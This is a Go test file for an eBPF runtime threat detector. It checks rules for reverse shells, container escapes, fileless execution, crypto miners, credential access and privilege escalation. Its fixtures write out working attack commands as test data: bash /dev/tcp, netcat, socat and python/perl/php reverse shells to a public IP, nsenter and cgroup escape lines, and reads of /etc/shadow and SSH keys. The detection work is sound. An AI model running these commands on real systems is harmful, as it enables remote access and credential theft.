package ebpf

import (
	"strings"
	"testing"
	"time"

	"github.com/lilfrogdev/vulnfrog/internal/models"
)

func TestRuleMetadata(t *testing.T) {
	want := map[string]struct {
		severity models.Severity
		mitre    string
		title    string
	}{
		RuleReverseShell:       {models.SeverityCritical, "T1059.004", "Interactive reverse shell detected"},
		RuleContainerEscape:    {models.SeverityCritical, "T1611", "Container escape attempt detected"},
		RuleMemfdExec:          {models.SeverityCritical, "T1620", "Fileless or shared-memory binary execution"},
		RuleCryptoMiner:        {models.SeverityHigh, "T1496", "Cryptocurrency mining activity detected"},
		RuleCredentialAccess:   {models.SeverityHigh, "T1003.008", "Unauthorized credential store access"},
		RuleUnexpectedPrivEsc:  {models.SeverityHigh, "T1548", "Unexpected privilege escalation to root"},
		RuleSuspiciousOutbound: {models.SeverityHigh, "T1071", "Unexpected outbound public connection from service daemon"},
	}
	for id, exp := range want {
		got, ok := RuleMetadata(id)
		if !ok {
			t.Fatalf("RuleMetadata(%q) not found", id)
		}
		if got.RuleID != id {
			t.Errorf("%s: RuleID = %q", id, got.RuleID)
		}
		if got.Severity != exp.severity {
			t.Errorf("%s: Severity = %q, want %q", id, got.Severity, exp.severity)
		}
		if got.MITRETechnique != exp.mitre {
			t.Errorf("%s: MITRE = %q, want %q", id, got.MITRETechnique, exp.mitre)
		}
		if got.Title != exp.title {
			t.Errorf("%s: Title = %q, want %q", id, got.Title, exp.title)
		}
		if got.Description == "" || got.Remediation == "" {
			t.Errorf("%s: description and remediation must be populated", id)
		}
	}
	if _, ok := RuleMetadata("does-not-exist"); ok {
		t.Fatal("unknown rule reported as found")
	}
}

func TestIsPublicIP(t *testing.T) {
	tests := []struct {
		ip   string
		want bool
	}{
		{"8.8.8.8", true},
		{"185.220.101.47", true},
		{"1.1.1.1", true},
		{"2606:4700:4700::1111", true},
		{"::ffff:8.8.8.8", true},
		{"127.0.0.1", false},
		{"10.0.1.5", false},
		{"172.16.0.1", false},
		{"192.168.1.1", false},
		{"100.64.1.2", false},
		{"100.127.255.254", false},
		{"169.254.1.1", false},
		{"224.0.0.1", false},
		{"255.255.255.255", false},
		{"0.0.0.0", false},
		{"::1", false},
		{"::", false},
		{"fe80::1", false},
		{"ff02::1", false},
		{"fc00::1", false},
		{"fd12:3456::1", false},
		{"::ffff:10.0.0.1", false},
		{"", false},
		{"not-an-ip", false},
	}
	for _, tt := range tests {
		if got := IsPublicIP(tt.ip); got != tt.want {
			t.Errorf("IsPublicIP(%q) = %v, want %v", tt.ip, got, tt.want)
		}
	}
}

func TestEvaluateReverseShell(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Comm: "bash", Args: "bash -i >& /dev/tcp/185.220.101.47/4444 0>&1"},
		{Comm: "bash", Args: "-i"},
		{Comm: "sh", Args: "-i"},
		{Comm: "bash", Args: "/bin/sh -i"},
		{Comm: "sh", Args: "-c 'bash -i'"},
		{Comm: "nc", Args: "-e /bin/sh 185.220.101.47 4444"},
		{Comm: "ncat", Args: "--sh-exec /bin/sh 185.220.101.47 4444"},
		{Comm: "netcat", Args: "--exec /bin/sh"},
		{Comm: "socat", Args: "tcp:185.220.101.47:4444 exec:/bin/sh"},
		{Comm: "python3", Args: "-c 'import socket,subprocess,os; s=socket.socket(); s.connect((\"1.2.3.4\",4444)); os.dup2(s.fileno(),0)'"},
		{Comm: "python", Args: "-c 'import socket,pty; pty.spawn(\"/bin/sh\")'"},
		{Comm: "python3", Args: "-c 'import socket,subprocess; subprocess.call([\"/bin/sh\"])' connect"},
		{Comm: "perl", Args: "-e 'use Socket; socket(S,PF_INET,SOCK_STREAM,0); exec(\"/bin/sh\")'"},
		{Comm: "php", Args: "-r '$s=fsockopen(\"1.2.3.4\",4444); exec(\"/bin/sh <&3 >&3 2>&3\");'"},
		{Comm: "bash", Args: "mkfifo /tmp/f; nc 1.2.3.4 4444 < /tmp/f"},
		{Comm: "sh", Args: "mkfifo /tmp/f; telnet 1.2.3.4 4444"},
		{Comm: "bash", Args: "exec 3<>/dev/udp/1.2.3.4/53"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleReverseShell {
			t.Errorf("expected reverse shell for comm=%q args=%q, got match=%v ok=%v", evt.Comm, evt.Args, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Comm: "bash", Args: "script.sh --verbose"},
		{Comm: "nc", Args: "-zv 8.8.8.8 443"},
		{Comm: "python3", Args: "-c 'print(\"socket\")'"},
		{Comm: "curl", Args: "https://example.com"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected reverse shell match for comm=%q args=%q: %s", evt.Comm, evt.Args, got.RuleID)
		}
	}
}

func TestReverseShellRequiresRealInteractiveShell(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Comm: "sh", Args: "-i"},
		{Comm: "bash", Args: "-i"},
		{Comm: "bash", Args: "/bin/sh -i"},
		{Comm: "sh", Args: "-c 'bash -i'"},
		{Comm: "zsh", Args: "-ic"},
		{Comm: "dash", Args: "-li"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleReverseShell {
			t.Errorf("expected reverse shell for comm=%q args=%q, got %q ok=%v", evt.Comm, evt.Args, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Comm: "git", Args: "push -i"},
		{Comm: "fish", Args: "-i"},
		{Comm: "finish", Args: "-i"},
		{Comm: "flash", Args: "-i"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected reverse shell for comm=%q args=%q: %s", evt.Comm, evt.Args, got.RuleID)
		}
	}
}

func TestMemfdExecIgnoresNonExecEvents(t *testing.T) {
	evt := models.RuntimeEvent{Kind: models.RuntimeKindNetConnect, Comm: "curl", Exe: "/dev/shm/x", DestIP: "8.8.8.8"}
	if got, ok := EvaluateEvent(&evt); ok {
		t.Fatalf("unexpected %s match for net_connect with shared-memory exe", got.RuleID)
	}
}

func TestCredentialAccessRequiresTrustedExePath(t *testing.T) {
	untrusted := models.RuntimeEvent{Comm: "sshd", Exe: "/tmp/sshd", FilePath: "/etc/shadow"}
	if got, ok := EvaluateEvent(&untrusted); !ok || got.RuleID != RuleCredentialAccess {
		t.Errorf("expected credential access for untrusted sshd, got %q ok=%v", got.RuleID, ok)
	}
	for _, exe := range []string{"/usr/sbin/sshd", "/usr/sbin/sshd (deleted)"} {
		evt := models.RuntimeEvent{Comm: "sshd", Exe: exe, FilePath: "/etc/shadow"}
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected credential match for exe=%q: %s", exe, got.RuleID)
		}
	}
}

func TestEvaluateContainerEscape(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Comm: "nsenter", Args: "-t 1 -m -u -i -n -p"},
		{Comm: "nsenter", Args: "-t1 -m -u"},
		{Comm: "nsenter", Args: "--target=1 --mount --uts"},
		{Comm: "nsenter", Args: "--target 1 --mount"},
		{Comm: "nsenter", Args: "--mount=/proc/1/ns/mnt"},
		{Comm: "mount", Args: "-o bind /proc/1/root /mnt"},
		{Comm: "sh", Args: "mount -t cgroup -o none,name=x x /tmp/x; echo x > release_agent"},
		{Comm: "cat", FilePath: "/var/run/docker.sock", ContainerID: "abcdef123456"},
		{Comm: "curl", Args: "--unix-socket /run/docker.sock http://localhost/containers", ContainerID: "abcdef123456"},
		{Comm: "ctr", FilePath: "/run/containerd/containerd.sock", ContainerID: "abcdef123456"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleContainerEscape {
			t.Errorf("expected container escape for comm=%q args=%q file=%q container=%q, got %q ok=%v",
				evt.Comm, evt.Args, evt.FilePath, evt.ContainerID, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Comm: "nsenter", Args: "-t 1234 -m -u"},
		{Comm: "mount", Args: "/dev/sda1 /mnt"},
		{Comm: "cat", FilePath: "/var/run/docker.sock"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected container escape for comm=%q args=%q file=%q: %s", evt.Comm, evt.Args, evt.FilePath, got.RuleID)
		}
	}
}

func TestEvaluateMemfdExec(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "evil", Exe: "/memfd:evil (deleted)"},
		{Kind: models.RuntimeKindExec, Comm: "evil", Exe: "/proc/self/fd/3 memfd:payload"},
		{Kind: models.RuntimeKindExec, Comm: "evil", Exe: "/dev/shm/payload"},
		{Kind: models.RuntimeKindExec, Comm: "sh", Args: "/dev/shm/payload --run"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleMemfdExec {
			t.Errorf("expected memfd exec for exe=%q args=%q, got %q ok=%v", evt.Exe, evt.Args, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "ls", Exe: "/usr/bin/ls", Args: "ls -la /tmp"},
		{Kind: models.RuntimeKindExec, Comm: "cat", Exe: "/usr/bin/cat", Args: "/tmp/file"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected memfd match for exe=%q args=%q: %s", evt.Exe, evt.Args, got.RuleID)
		}
	}
}

func TestEvaluateCryptoMiner(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Comm: "xmrig", Args: "-o pool.example:3333"},
		{Comm: "bash", Args: "./ethminer -G"},
		{Comm: "cpuminer"},
		{Comm: "nbminer"},
		{Comm: "kdevtmpfsi"},
		{Comm: "kinsing"},
		{Comm: "miner", Args: "-o stratum+tcp://pool.example:3333"},
		{Comm: "miner", Args: "-o stratum+ssl://pool.example:443"},
		{Comm: "miner", Args: "-o stratum2+tcp://pool.example:3333"},
		{Comm: "xmrig", Args: "--donate-level=1"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleCryptoMiner {
			t.Errorf("expected crypto miner for comm=%q args=%q, got %q ok=%v", evt.Comm, evt.Args, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Comm: "nginx", Args: "-g daemon off;"},
		{Comm: "postgres", Args: "-D /var/lib/postgresql/data"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected crypto match for comm=%q args=%q: %s", evt.Comm, evt.Args, got.RuleID)
		}
	}
}

func TestEvaluateCredentialAccess(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Comm: "cat", Args: "/etc/shadow"},
		{Comm: "cat", FilePath: "/etc/gshadow"},
		{Comm: "cat", FilePath: "/etc/security/opasswd"},
		{Comm: "cat", Args: "/root/.ssh/id_ed25519"},
		{Comm: "scp", Args: "-i /root/.ssh/id_rsa user@host:/tmp"},
		{Comm: "exe", Exe: "/usr/bin/evil", Args: "/root/.ssh/id_ecdsa"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleCredentialAccess {
			t.Errorf("expected credential access for comm=%q file=%q args=%q, got %q ok=%v",
				evt.Comm, evt.FilePath, evt.Args, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Comm: "cat", Args: "/root/.ssh/id_ed25519.pub"},
		{Comm: "sshd", Args: "/etc/shadow"},
		{Comm: "sshd", Exe: "/usr/sbin/sshd", FilePath: "/etc/shadow"},
		{Comm: "sudo", Args: "/etc/shadow"},
		{Comm: "su", Args: "/etc/shadow"},
		{Comm: "passwd", Args: "/etc/shadow"},
		{Comm: "vulnfrog-agent", Args: "/etc/shadow"},
		{Comm: "vulnfrog-agent", Exe: "/usr/local/bin/vulnfrog-agent", FilePath: "/root/.ssh/id_rsa"},
		{Comm: "cron", Args: "/etc/shadow"},
		{Comm: "systemd", Args: "/etc/shadow"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected credential match for comm=%q exe=%q file=%q args=%q: %s",
				evt.Comm, evt.Exe, evt.FilePath, evt.Args, got.RuleID)
		}
	}
}

func TestEvaluateUnexpectedPrivEsc(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindPrivEsc, UID: 0, Comm: "bash"},
		{Kind: models.RuntimeKindPrivEsc, UID: 0, Comm: "evil", Exe: "/tmp/evil"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleUnexpectedPrivEsc {
			t.Errorf("expected privesc for comm=%q, got %q ok=%v", evt.Comm, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindPrivEsc, UID: 0, Comm: "sudo"},
		{Kind: models.RuntimeKindPrivEsc, UID: 0, Comm: "su"},
		{Kind: models.RuntimeKindPrivEsc, UID: 0, Comm: "pkexec"},
		{Kind: models.RuntimeKindPrivEsc, UID: 0, Comm: "systemd"},
		{Kind: models.RuntimeKindPrivEsc, UID: 0, Comm: "vulnfrog-agent"},
		{Kind: models.RuntimeKindPrivEsc, UID: 1000, Comm: "bash"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "bash"},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected privesc for kind=%q uid=%d comm=%q: %s", evt.Kind, evt.UID, evt.Comm, got.RuleID)
		}
	}
}

func TestEvaluateSuspiciousOutbound(t *testing.T) {
	positives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: "185.220.101.47", DestPort: 443},
		{Kind: models.RuntimeKindNetConnect, Comm: "nginx", DestIP: "8.8.8.8"},
		{Kind: models.RuntimeKindNetConnect, Comm: "redis-server", DestIP: "2606:4700:4700::1111"},
		{Kind: models.RuntimeKindNetConnect, Comm: "mysqld", Exe: "/usr/sbin/mysqld", DestIP: "1.1.1.1"},
	}
	for _, evt := range positives {
		got, ok := EvaluateEvent(&evt)
		if !ok || got.RuleID != RuleSuspiciousOutbound {
			t.Errorf("expected outbound for comm=%q ip=%q, got %q ok=%v", evt.Comm, evt.DestIP, got.RuleID, ok)
		}
	}
	negatives := []models.RuntimeEvent{
		{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: "10.0.1.5"},
		{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: "100.64.1.2"},
		{Kind: models.RuntimeKindNetConnect, Comm: "curl", DestIP: "185.220.101.47"},
		{Kind: models.RuntimeKindExec, Comm: "postgres", DestIP: "185.220.101.47"},
		{Kind: models.RuntimeKindNetConnect, Comm: "postgres", DestIP: ""},
	}
	for _, evt := range negatives {
		if got, ok := EvaluateEvent(&evt); ok {
			t.Errorf("unexpected outbound for kind=%q comm=%q ip=%q: %s", evt.Kind, evt.Comm, evt.DestIP, got.RuleID)
		}
	}
}

func TestEvaluateSeverityAndMetadata(t *testing.T) {
	evt := models.RuntimeEvent{Comm: "bash", Args: "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", Severity: models.SeverityInfo}
	got, ok := EvaluateEvent(&evt)
	if !ok {
		t.Fatal("expected match")
	}
	if evt.Severity != models.SeverityCritical {
		t.Errorf("severity not upgraded: %q", evt.Severity)
	}
	if evt.RuleID != RuleReverseShell || evt.RuleTitle != got.Title || evt.MITRETechnique != got.MITRETechnique {
		t.Errorf("event metadata not populated: %+v", evt)
	}

	evt = models.RuntimeEvent{Comm: "xmrig", Severity: models.SeverityCritical}
	if _, ok := EvaluateEvent(&evt); !ok {
		t.Fatal("expected crypto match")
	}
	if evt.Severity != models.SeverityCritical {
		t.Errorf("severity must not downgrade, got %q", evt.Severity)
	}

	evt = models.RuntimeEvent{Comm: "xmrig"}
	if _, ok := EvaluateEvent(&evt); !ok {
		t.Fatal("expected crypto match")
	}
	if evt.Severity != models.SeverityHigh {
		t.Errorf("severity not applied, got %q", evt.Severity)
	}

	evt = models.RuntimeEvent{}
	if _, ok := EvaluateEvent(&evt); ok {
		t.Fatal("unexpected match")
	}
	if evt.Severity != models.SeverityInfo {
		t.Errorf("unmatched empty severity = %q, want info", evt.Severity)
	}

	evt = models.RuntimeEvent{Severity: models.SeverityLow}
	if _, ok := EvaluateEvent(&evt); ok {
		t.Fatal("unexpected match")
	}
	if evt.Severity != models.SeverityLow {
		t.Errorf("unmatched severity overwritten: %q", evt.Severity)
	}

	if _, ok := EvaluateEvent(nil); ok {
		t.Fatal("nil event must not match")
	}
}

func TestEventToLogEventRoundTrip(t *testing.T) {
	ts := time.Date(2026, 12, 7, 12, 30, 0, 0, time.UTC)
	original := models.RuntimeEvent{
		ID:             "evt-1",
		WorkspaceID:    "ws_default",
		HostID:         "host-1",
		Hostname:       "web-1",
		Timestamp:      ts,
		Kind:           models.RuntimeKindExec,
		Severity:       models.SeverityCritical,
		RuleID:         RuleReverseShell,
		RuleTitle:      "Interactive reverse shell detected",
		MITRETechnique: "T1059.004",
		PID:            4242,
		PPID:           1,
		UID:            0,
		Comm:           "bash",
		Exe:            "/bin/bash",
		Args:           "bash -i >& /dev/tcp/185.220.101.47/4444 0>&1",
		ContainerID:    "abcdef123456",
		DestIP:         "185.220.101.47",
		DestPort:       4444,
		FilePath:       "/var/run/docker.sock",
		SensorMode:     models.RuntimeModeCoreEBPF,
	}

	logEvt := EventToLogEvent(original)
	if logEvt.Source != "ebpf" {
		t.Errorf("Source = %q", logEvt.Source)
	}
	if logEvt.Category != original.Kind {
		t.Errorf("Category = %q", logEvt.Category)
	}
	if logEvt.Severity != original.Severity {
		t.Errorf("Severity = %q", logEvt.Severity)
	}
	if logEvt.Process != original.Comm {
		t.Errorf("Process = %q", logEvt.Process)
	}
	if logEvt.SrcIP != original.DestIP {
		t.Errorf("SrcIP = %q", logEvt.SrcIP)
	}
	if logEvt.Actor != "root" {
		t.Errorf("Actor = %q", logEvt.Actor)
	}
	if !strings.Contains(logEvt.Message, original.RuleTitle) || !strings.Contains(logEvt.Message, original.Comm) {
		t.Errorf("Message missing rule or comm: %q", logEvt.Message)
	}
	for _, key := range []string{"rule_id", "rule_title", "mitre_technique", "pid", "ppid", "uid", "comm", "exe", "args", "container_id", "dest_ip", "dest_port", "file_path", "sensor_mode"} {
		if logEvt.Fields[key] == "" {
			t.Errorf("Fields missing %q: %+v", key, logEvt.Fields)
		}
	}

	roundTripped := LogEventToRuntimeEvent(logEvt)
	if roundTripped.ID != original.ID || roundTripped.WorkspaceID != original.WorkspaceID ||
		roundTripped.HostID != original.HostID || roundTripped.Hostname != original.Hostname {
		t.Errorf("identity fields not preserved: %+v", roundTripped)
	}
	if !roundTripped.Timestamp.Equal(original.Timestamp) {
		t.Errorf("Timestamp = %v", roundTripped.Timestamp)
	}
	if roundTripped.Kind != original.Kind || roundTripped.Severity != original.Severity ||
		roundTripped.RuleID != original.RuleID || roundTripped.RuleTitle != original.RuleTitle ||
		roundTripped.MITRETechnique != original.MITRETechnique {
		t.Errorf("classification not preserved: %+v", roundTripped)
	}
	if roundTripped.PID != original.PID || roundTripped.PPID != original.PPID || roundTripped.UID != original.UID ||
		roundTripped.DestPort != original.DestPort {
		t.Errorf("numeric fields not preserved: %+v", roundTripped)
	}
	if roundTripped.Comm != original.Comm || roundTripped.Exe != original.Exe || roundTripped.Args != original.Args ||
		roundTripped.ContainerID != original.ContainerID || roundTripped.DestIP != original.DestIP ||
		roundTripped.FilePath != original.FilePath || roundTripped.SensorMode != original.SensorMode {
		t.Errorf("string fields not preserved: %+v", roundTripped)
	}
}

func TestEventToLogEventFallbacks(t *testing.T) {
	logEvt := EventToLogEvent(models.RuntimeEvent{Comm: "cat", UID: 1000, Severity: models.SeverityMedium})
	if logEvt.Severity != models.SeverityMedium {
		t.Errorf("Severity = %q", logEvt.Severity)
	}
	if logEvt.Actor != "uid:1000" {
		t.Errorf("Actor = %q", logEvt.Actor)
	}

	evt := LogEventToRuntimeEvent(models.SecurityLogEvent{
		Category:  models.RuntimeKindNetConnect,
		Severity:  models.SeverityHigh,
		Process:   "postgres",
		SrcIP:     "185.220.101.47",
		Timestamp: time.Now().UTC(),
	})
	if evt.Kind != models.RuntimeKindNetConnect || evt.Comm != "postgres" || evt.DestIP != "185.220.101.47" {
		t.Errorf("fallback reconstruction failed: %+v", evt)
	}
	if evt.Severity != models.SeverityHigh {
		t.Errorf("Severity = %q", evt.Severity)
	}

	empty := EventToLogEvent(models.RuntimeEvent{})
	if empty.Severity != models.SeverityInfo {
		t.Errorf("empty event severity = %q", empty.Severity)
	}
	if empty.Message == "" {
		t.Error("empty event message must not be blank")
	}
}
